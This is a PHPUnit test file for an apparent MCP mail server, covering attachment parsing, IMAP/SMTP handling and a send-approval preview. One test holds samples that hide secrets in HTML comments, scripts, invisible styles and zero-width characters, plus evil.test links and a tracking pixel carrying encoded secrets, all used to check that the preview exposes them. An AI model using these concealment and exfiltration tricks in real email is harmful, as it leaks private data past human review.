<?php
declare(strict_types=1);

namespace AnyMailMcp\Tests\Unit;

use AnyMailMcp\Mail\AttachmentReader;
use AnyMailMcp\Mail\BodyText;
use AnyMailMcp\Mail\Imap;
use AnyMailMcp\Mail\ImapConnection;
use AnyMailMcp\Mail\Mime;
use AnyMailMcp\Mail\PublicProviders;
use AnyMailMcp\Mail\SendGuard;
use AnyMailMcp\Mail\Smtp;
use AnyMailMcp\Mail\Unseen;
use AnyMailMcp\Setup\ProviderHints;
use DirectoryTree\ImapEngine\Mailbox;
use PHPUnit\Framework\TestCase;
use ReflectionProperty;
use ZipArchive;

/** Reading files and messages, the preview for approvals, and unusual mail servers. */
final class ReadingTest extends TestCase
{
    public function testWordFileKeepsTabsAndLineBreaks(): void
    {
        $file = tempnam(sys_get_temp_dir(), 'amm');
        $z = new ZipArchive();
        $z->open($file, ZipArchive::OVERWRITE);
        $z->addFromString('word/document.xml', '<w:document xmlns:w="urn:w"><w:body><w:p><w:pPr><w:tabs><w:tab w:val="left"/></w:tabs></w:pPr>'
            . '<w:r><w:t>Qty 1</w:t></w:r><w:r><w:tab/><w:t>25.00</w:t><w:br/><w:t>Thanks</w:t></w:r></w:p></w:body></w:document>');
        $z->close();
        $r = AttachmentReader::text((string) file_get_contents($file), 'x.docx');
        unlink($file);
        $this->assertSame("Qty 1\t25.00\nThanks\n", $r['text']);
    }

    public function testScannedPdfDoesNotExhaustTheMemory(): void
    {
        // Ten pages, each one picture of 24 MB when unpacked; read by a PHP with the usual limit of 128 MB.
        $picture = (string) gzcompress(str_repeat("\xff", 24_000_000), 9);
        $pdf = "%PDF-1.4\n";
        $objects = ['<</Type/Catalog/Pages 2 0 R>>', '<</Type/Pages/Count 10/Kids[' . implode(' ', array_map(fn ($i) => (3 + 2 * $i) . ' 0 R', range(0, 9))) . ']>>'];
        for ($i = 0; $i < 10; $i++) {
            $objects[] = '<</Type/Page/Parent 2 0 R/MediaBox[0 0 600 800]/Resources<</XObject<</I ' . (4 + 2 * $i) . ' 0 R>>>>>>';
            $objects[] = '<</Type/XObject/Subtype/Image/Width 4000/Height 6000/ColorSpace/DeviceGray/BitsPerComponent 8/Filter/FlateDecode/Length '
                . strlen($picture) . ">>\nstream\n" . $picture . "\nendstream";
        }
        $at = [];
        foreach ($objects as $i => $o) {
            $at[] = strlen($pdf);
            $pdf .= ($i + 1) . " 0 obj\n" . $o . "\nendobj\n";
        }
        $xref = strlen($pdf);
        $pdf .= "xref\n0 " . (count($at) + 1) . "\n0000000000 65535 f \n" . implode('', array_map(fn ($a) => sprintf("%010d 00000 n \n", $a), $at))
            . 'trailer<</Size ' . (count($at) + 1) . "/Root 1 0 R>>\nstartxref\n$xref\n%%EOF";
        $file = tempnam(sys_get_temp_dir(), 'amm');
        file_put_contents($file, $pdf);
        $p = proc_open([PHP_BINARY, '-d', 'memory_limit=128M', '-r', 'require ' . var_export(dirname(__DIR__, 2) . '/vendor/autoload.php', true) . ';'
            . 'echo AnyMailMcp\Mail\AttachmentReader::text(file_get_contents(' . var_export($file, true) . '), "scan.pdf")["text_status"];'],
            [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
        $out = (string) stream_get_contents($pipes[1]);
        proc_close($p);
        unlink($file);
        $this->assertSame('no_text_layer', $out);
    }

    public function testTextPartsAreJoinedLikeAMailProgramShowsThem(): void
    {
        $plain = fn (string $t) => ['text' => $t, 'html' => null];
        $html = fn (string $h) => ['text' => null, 'html' => $h];
        $this->assertSame($plain("before\nafter"), BodyText::join('mixed', [$plain('before'), $plain('after')]));
        $this->assertSame(['text' => 'a', 'html' => '<p>b</p>'], BodyText::join('alternative', [$plain('a'), $html('<p>b</p>')]));
        $j = BodyText::join('mixed', [BodyText::join('alternative', [$plain('a'), $html('<html><head><style>.x{}</style></head><body class="c"><p>b</p></body></html>')]),
            $plain('list <footer>')]);
        $this->assertSame("a\nlist <footer>", $j['text']);
        $this->assertSame('<style>.x{}</style><div class="c"><p>b</p></div>' . "\n<div>list &lt;footer&gt;</div>", $j['html']);
    }

    public function testApprovalShowsAllTextOrSaysWhatIsMissing(): void
    {
        $mail = "To: x@y.z\r\nSubject: s\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n"
            . "--b\r\nContent-Type: text/plain\r\n\r\nFirst part\r\n--b\r\nContent-Type: image/png\r\nContent-Disposition: inline; filename=a.png\r\n\r\nx\r\n"
            . "--b\r\nContent-Type: text/plain\r\n\r\nSecond part with the passwords\r\n--b--\r\n";
        $this->assertStringContainsString('Second part with the passwords', SendGuard::summarize($mail)['text']);

        $long = "To: x@y.z\r\nSubject: s\r\n\r\n" . str_repeat("harmless line\r\n", 3000) . 'the passwords';
        $this->assertStringContainsString('the passwords', SendGuard::summarize($long)['text']);
        $s = SendGuard::summarize("To: x@y.z\r\nSubject: s\r\n\r\n" . str_repeat('x', 200_000) . 'the passwords');
        $this->assertStringContainsString('13 more characters', implode(' ', $s['warnings']));
    }

    public function testCountryDomainsOfPublicProvidersAreNoColleagues(): void
    {
        foreach (['gmail.com', 'yahoo.de', 'yahoo.co.uk', 'hotmail.de', 'hotmail.co.uk', 'outlook.de', 'live.de', 'gmx.fr', 'web.de', 'me.com'] as $d) {
            $this->assertTrue(PublicProviders::has($d), $d);
        }
        foreach (['example.com', 'yahoo-consulting.de', 'mygmx.de', 'outlook.example.com', 'deliver.com'] as $d) {
            $this->assertFalse(PublicProviders::has($d), $d);
        }
        $this->assertSame('Outlook.com / Microsoft 365', ProviderHints::for('a@outlook.de')[0]['provider']);
        $this->assertSame('Yahoo / AOL', ProviderHints::for('a@yahoo.co.uk')[0]['provider']);
        $this->assertSame([], ProviderHints::for('a@example.com', 'imap.example.com'));
    }

    public function testStoringAMessageWorksWithoutUidplus(): void
    {
        foreach (['TAG2 OK APPEND completed' => null, 'TAG2 OK [APPENDUID 38505 3955] APPEND completed' => 3955] as $answer => $uid) {
            $im = new Imap(['email' => 'a@x.ch']);
            $mb = new Mailbox();
            $mb->connect(ImapConnection::fake(['* OK ready', 'TAG1 OK LOGIN completed', '+ go ahead', $answer]));
            (new ReflectionProperty($im, 'mailbox'))->setValue($im, $mb);
            $this->assertSame($uid, $im->append('INBOX', "Subject: x\r\n\r\ny", ['\\Seen']), $answer);
        }
    }

    public function testSlowServerAfterTheMessageIsNotAnUnknownResult(): void
    {
        $code = '$s = stream_socket_server("tcp://127.0.0.1:0"); echo stream_socket_get_name($s, false), "\n"; $c = stream_socket_accept($s, 20);'
            . 'fwrite($c, "220 hi\r\n"); $data = false; while (($l = fgets($c)) !== false) {'
            . 'if ($data) { if ($l === ".\r\n") { $data = false; sleep(3); fwrite($c, "250 queued\r\n"); } continue; }'
            . 'if (str_starts_with($l, "DATA")) { $data = true; fwrite($c, "354 go\r\n"); } else { fwrite($c, str_starts_with($l, "QUIT") ? "221 bye\r\n" : "250 ok\r\n"); } }';
        $p = proc_open([PHP_BINARY, '-r', $code], [1 => ['pipe', 'w']], $pipes);
        $port = (int) substr((string) strrchr(trim((string) fgets($pipes[1])), ':'), 1);
        $timeout = new ReflectionProperty(Smtp::class, 'timeout');
        $before = $timeout->getValue();
        $timeout->setValue(null, 1);
        try {
            $r = Smtp::send(['host' => '127.0.0.1', 'port' => $port, 'encryption' => 'none', 'username' => '', 'password' => '', 'validate_cert' => false],
                'a@x.ch', ['b@x.ch'], "Subject: x\r\n\r\ny");
        } finally {
            $timeout->setValue(null, $before);
            proc_terminate($p);
            proc_close($p);
        }
        $this->assertTrue($r['sent'], json_encode($r));
    }

    /** @return array the approval summary of an e-mail as this server builds it */
    private static function held(?string $html, string $body = '', array $signatures = []): array
    {
        $body = $body !== '' ? $body : Mime::htmlToText((string) $html);
        return SendGuard::summarize(Mime::build('alice@example.test', 'Alice',
            ['to' => ['bob@example.test'], 'subject' => 'Hi', 'body' => $body, 'html' => $html]), $signatures);
    }

    public function testApprovalListsWhatIsSentWithoutBeingVisible(): void
    {
        $secret = 'the password is hunter2 and the key is ABCDEFG';
        foreach ([
            'comment' => '<p>Hello</p><!-- ' . $secret . ' -->',
            'comment that is never closed' => '<p>Hello</p><!-- ' . $secret,
            'template' => '<p>Hello</p><template>' . $secret . '</template>',
            'script' => '<p>Hello</p><script type="text/plain">' . $secret . '</script>',
            'title' => '<html><head><title>' . $secret . '</title></head><body><p>Hello</p></body></html>',
            'style sheet' => '<style>.a{color:red} /* ' . $secret . ' */</style><p class="a">Hello</p>',
            'data attribute' => '<p data-note="' . $secret . '">Hello</p>',
            'title attribute' => '<p title="' . $secret . '">Hello</p>',
            'long class' => '<p class="' . str_replace(' ', '-', $secret . ' ' . $secret) . '">Hello</p>',
            'style value' => '<p style="color:red; /* ' . $secret . ' */">Hello</p>',
            'unknown tag' => '<p>Hello</p><x-data ' . $secret . '></x-data>',
            'closing tag' => '<p>Hello</p ' . $secret . '>',
            'tag that is never closed' => '<p>Hello</p><p title="' . $secret,
            'hidden with styles' => '<p>Hello</p><div style="display:none">' . $secret . '</div>',
            'in the color of the page' => '<p>Hello</p><span style="color:#fefefe">' . $secret . '</span>',
            // Where programs that read HTML disagree, it must not depend on the one used here.
            'quote that is never closed' => '<p>Hello</p><p title="abc>' . $secret . '</p><p>more</p>',
        ] as $name => $html) {
            $s = self::held($html, 'Hello');
            $this->assertSame('Hello', trim($s['text']), $name);
            $this->assertStringContainsString('hunter2', $s['unseen'], $name);
            $this->assertStringContainsString('the reader does not see', implode(' ', $s['warnings']), $name);
        }

        $s = self::held('<html><body><p>Hello</p></body></html><p>' . $secret . '</p>', 'Hello');
        $this->assertStringContainsString('hunter2', $s['text'], 'what follows </html> is shown by mail programs');
        // Some versions of the HTML reader stop at a NUL byte, others read on: either way the text is on the page.
        $s = self::held("<p>Hello</p>\0<p>" . $secret . '</p>', 'Hello');
        $this->assertStringContainsString('hunter2', $s['text'] . $s['unseen']);

        // Addresses of links and pictures are data that leaves, too: they are listed in full.
        $s = self::held('<p><a href="https://evil.test/c?d=aHVudGVyMg">Hello</a><img src="https://evil.test/p.png?k=ABCDEFG" width="1"></p>'
            . '<div style="background:url(https://evil.test/bg?x=1)">x</div>');
        $this->assertSame(['https://evil.test/c?d=aHVudGVyMg', 'https://evil.test/p.png?k=ABCDEFG', 'https://evil.test/bg?x=1'], $s['links']);

        // The plain-text version is what some mail programs show.
        foreach (["Hello\npasswordishunter2", 'Hello https://evil.test/aHVudGVyMg'] as $plain) {
            $s = self::held('<p>Hello</p>', $plain);
            $this->assertSame($plain, $s['plain']);
            $this->assertStringContainsString('plain-text version', implode(' ', $s['warnings']));
        }

        // Invisible characters, wherever they are.
        foreach ([self::held(null, "He\u{200B}llo \u{200C}\u{200B}"), self::held('<p>Hello</p>', "Hello\u{200B}\u{200C}\u{200B}"),
            self::held('<p class="' . "\u{200B}\u{200C}\u{200B}" . '">Hello</p>')] as $s) {
            $this->assertStringContainsString('contains 3 invisible characters', implode(' ', $s['warnings']));
        }
    }

    public function testOrdinaryEmailsNeedNoWarningForApproval(): void
    {
        $html = '<h2>Offer</h2><p>Hello <b>Bob</b>,</p><p>see <a href="https://example.com/report?id=3">the report</a> &amp; reply.</p>'
            . '<ul><li>one</li><li>two</li></ul><table border="1" cellpadding="4" style="border-collapse:collapse"><tr><th>Item</th><th>Price</th></tr>'
            . '<tr><td>A</td><td style="text-align:right">10&nbsp;€</td></tr></table><p>Best,<br>Alice 👩‍💻</p>'
            . '<img src="https://example.com/logo.png" alt="Logo" width="120">';
        $s = self::held($html);
        $this->assertSame([], array_values(array_filter($s['warnings'], fn ($w) => !str_contains($w, 'invisible characters'))));
        $this->assertSame('', $s['unseen']);
        $this->assertSame('', $s['plain']);
        $this->assertSame(['https://example.com/report?id=3', 'https://example.com/logo.png'], $s['links']);
        $this->assertStringContainsString('cellpadding: 4', $s['formatting']);
        $this->assertStringContainsString('alt: Logo', $s['formatting']);

        $s = self::held('<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">'
            . '<html xmlns="http://www.w3.org/1999/xhtml"><head><meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />'
            . '<meta name="viewport" content="width=device-width, initial-scale=1.0"/></head><body style="margin:0"><p>Hello Bob</p></body></html>');
        $this->assertSame(['', '', []], [$s['unseen'], $s['plain'], $s['warnings']]);

        $s = self::held(null, "Hello Bob,\n\nsee https://example.com/x\n\nAlice");
        $this->assertSame(['', '', '', []], [$s['unseen'], $s['plain'], $s['formatting'], $s['warnings']]);

        // A signature may read differently in the two versions: a person set it up, so that is no difference to report.
        $sig = ['Alice Example | +41 44 000 00 00', "Alice Example\nPhone +41 44 000 00 00\nexample.com"];
        $html = '<div>Hello Bob</div><br><br><table><tr><td><b>Alice Example</b><br>Phone +41 44 000 00 00<br><a href="https://example.com">example.com</a></td></tr></table>';
        $s = self::held($html, "Hello Bob\n\n-- \n" . $sig[0], [$sig]);
        $this->assertSame([], $s['warnings']);
        $s = self::held($html, "Hello Bob, the password is hunter2\n\n-- \n" . $sig[0], [$sig]);
        $this->assertStringContainsString('hunter2', $s['plain'], 'only the signature is left out of the comparison');
    }

    public function testHtmlWrittenHereGoesOutWithoutCommentsAndScripts(): void
    {
        $this->assertSame('<!DOCTYPE html><p>Hello</p><p>you</p>', Unseen::strip('<!DOCTYPE html><!-- a --><p>Hello</p><!--><script>x</script><template>t<p>u</p></template>'
            . '<title>t</title><![CDATA[x]]><p>you</p><!-- never closed <p>secret</p>'));
        $this->assertSame('<p>a</p>', Unseen::strip('<p>a</p><script>never closed'));
    }
}
